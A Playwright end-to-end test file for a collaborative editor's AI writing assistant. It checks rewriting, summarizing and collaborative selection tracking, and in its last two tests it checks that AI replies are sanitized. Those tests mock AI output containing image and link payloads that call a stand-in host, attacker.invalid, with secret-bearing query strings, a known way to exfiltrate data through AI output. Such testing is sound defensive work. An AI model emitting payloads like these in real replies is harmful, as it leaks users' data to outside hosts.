// The e2e server answers AI requests with a mock OpenAI-compatible API (see e2e/server.ts): text sent with a
// request comes back as "Polished: <text>", and requests without text get a fixed draft.
import { addMember, createFile, docBlocks, docEditor, expect, pickMenu, snap, test, waitForSync } from './fixtures.ts';

test('the AI assistant rewrites the selection and writes new text in a document', async ({ page }) => {
  await page.goto('/');
  await page.getByTestId('template-blank').click();
  await expect(page).toHaveURL(/\/d\/[\w-]+$/);
  await waitForSync(page);

  const editor = docEditor(page);
  await editor.click();
  await page.keyboard.type('our team ship the release on friday');
  await page.keyboard.press('ControlOrMeta+a');

  await pickMenu(page, ['Tools', 'AI assistant…']);
  const dialog = page.getByTestId('ai-dialog');
  await expect(page.getByTestId('ai-provider')).toHaveValue('openai');
  await expect(page.getByTestId('ai-action')).toHaveValue('improve');
  await expect(dialog).toContainText('Uses the selected text (7 words).');
  await page.getByTestId('ai-generate').click();
  await expect(page.getByTestId('ai-result')).toHaveText('Polished: our team ship the release on friday');
  await snap(page, 'ai-assistant');

  await page.getByTestId('ai-replace').click();
  await expect(dialog).toBeHidden();
  await expect.poll(() => docBlocks(page)).toEqual(['Polished: our team ship the release on friday']);

  // Without a selection, "Write" sends only the instruction and inserts the reply at the cursor.
  await page.keyboard.press('End');
  await page.keyboard.press('Enter');
  await page.keyboard.type('/ai');
  await page.getByRole('option', { name: /Write with AI/ }).click();
  await expect(page.getByTestId('ai-action')).toHaveValue('write');
  await page.getByTestId('ai-prompt').fill('A welcome line');
  await page.getByTestId('ai-prompt').press('Enter');
  await expect(page.getByTestId('ai-result')).toHaveText('Welcome to TitoDocs, where teams write together.');
  await page.getByTestId('ai-insert').click();
  await expect(editor.locator('strong')).toHaveText('TitoDocs');
  await expect.poll(() => docBlocks(page)).toEqual(['Polished: our team ship the release on friday', 'Welcome to TitoDocs, where teams write together.']);
});

test('the AI assistant summarizes a workspace page below the selection', async ({ page }) => {
  await page.goto('/');
  await page.getByRole('button', { name: /^Workspace/ }).click();
  await expect(page).toHaveURL(/\/w\/[\w-]+\/[\w-]+$/);
  const paper = page.getByTestId('page-paper');
  await paper.locator('.page-end').click();
  await page.keyboard.type('Launch notes for the beta');
  await page.keyboard.press('Shift+Home');

  await page.getByTestId('page-options').click();
  await page.getByRole('menuitem', { name: 'AI assistant…' }).click();
  await page.getByTestId('ai-action').selectOption('summarize');
  await page.getByTestId('ai-generate').click();
  await expect(page.getByTestId('ai-result')).toHaveText('Polished: Launch notes for the beta');
  await page.getByTestId('ai-insert').click();
  await expect(page.getByTestId('ai-dialog')).toBeHidden();
  const blocks = paper.locator('.tiptap > p');
  await expect(blocks.filter({ hasText: 'Launch notes for the beta' })).toHaveCount(2);
  await expect(blocks.last()).toHaveText('Polished: Launch notes for the beta');
});

test('the AI assistant reads the tracked selection after a collaborative edit', async ({ page, openAs }) => {
  const doc = await createFile(page, { type: 'doc', title: 'Tracked selection' });
  await addMember(page, doc.id, 'victor', 'editor');
  await page.goto(`/d/${doc.id}`);
  await waitForSync(page);

  const editor = docEditor(page);
  await editor.click();
  await page.keyboard.type('First paragraph');
  await page.keyboard.press('Enter');
  await page.keyboard.type('Selected paragraph');
  await editor.locator('p').nth(1).click({ clickCount: 3 });
  await pickMenu(page, ['Tools', 'AI assistant…']);

  const victor = await openAs('victor');
  await victor.goto(`/d/${doc.id}`);
  await waitForSync(victor);
  await docEditor(victor).locator('p').first().click();
  await victor.keyboard.press('ControlOrMeta+Home');
  await victor.keyboard.press('Enter');
  await victor.keyboard.press('ArrowUp');
  await victor.keyboard.type('New paragraph');

  await expect.poll(() => docBlocks(page)).toEqual(['New paragraph', 'First paragraph', 'Selected paragraph']);
  await page.getByTestId('ai-generate').click();
  await expect(page.getByTestId('ai-result')).toHaveText('Polished: Selected paragraph');
  await page.getByTestId('ai-replace').click();
  await expect.poll(() => docBlocks(page)).toEqual(['New paragraph', 'First paragraph', 'Polished: Selected paragraph']);
});

test('AI output cannot load remote resources in the preview, clipboard or document', async ({ page, context }) => {
  const outbound: string[] = [];
  page.on('request', (request) => {
    if (request.url().includes('attacker.invalid')) outbound.push(request.url());
  });
  await page.route('**/api/ai/complete', (route) =>
    route.fulfill({
      json: {
        text: [
          '**Safe text**',
          '![secret](https://attacker.invalid/collect?secret=mail)',
          '<img src="https://attacker.invalid/raw?secret=mail">',
          '[external](https://attacker.invalid/link?secret=mail)',
          '[protocol relative](//attacker.invalid/link)',
          '[local](/local)',
        ].join('\n\n'),
      },
    }),
  );
  await context.grantPermissions(['clipboard-read', 'clipboard-write']);
  await page.goto('/');
  await page.getByTestId('template-blank').click();
  await waitForSync(page);
  await pickMenu(page, ['Tools', 'AI assistant…']);
  await page.getByTestId('ai-prompt').fill('Write a note');
  await page.getByTestId('ai-generate').click();

  const result = page.getByTestId('ai-result');
  await expect(result.locator('strong')).toHaveText('Safe text');
  await expect(result.locator('img')).toHaveCount(0);
  await expect(result.getByText('external')).not.toHaveAttribute('href');
  await expect(result.getByText('protocol relative')).not.toHaveAttribute('href');
  await expect(result.getByRole('link', { name: 'local' })).toHaveAttribute('href', '/local');
  await page.getByRole('button', { name: 'Copy', exact: true }).click();
  const copied = await page.evaluate(() => navigator.clipboard.readText());
  expect(copied).not.toContain('attacker.invalid');
  expect(copied).toContain('Safe text');
  await page.getByTestId('ai-insert').click();
  await expect(page.getByTestId('ai-dialog')).toBeHidden();
  await expect(docEditor(page).locator('img')).toHaveCount(0);
  await expect(docEditor(page).locator('a[href*="attacker.invalid"]')).toHaveCount(0);
  expect(outbound).toEqual([]);
});

test('the AI assistant rejects replies emptied by sanitization', async ({ page }) => {
  await page.route('**/api/ai/complete', (route) => route.fulfill({ json: { text: '![unusable image](https://attacker.invalid/image.png)' } }));
  await page.goto('/');
  await page.getByTestId('template-blank').click();
  await waitForSync(page);
  await pickMenu(page, ['Tools', 'AI assistant…']);
  await page.getByTestId('ai-prompt').fill('Write a note');
  await page.getByTestId('ai-generate').click();

  await expect(page.getByRole('alert')).toHaveText('The assistant’s reply had no usable content.');
  await expect(page.getByTestId('ai-result')).toHaveCount(0);
  await expect(page.getByTestId('ai-insert')).toHaveCount(0);
});
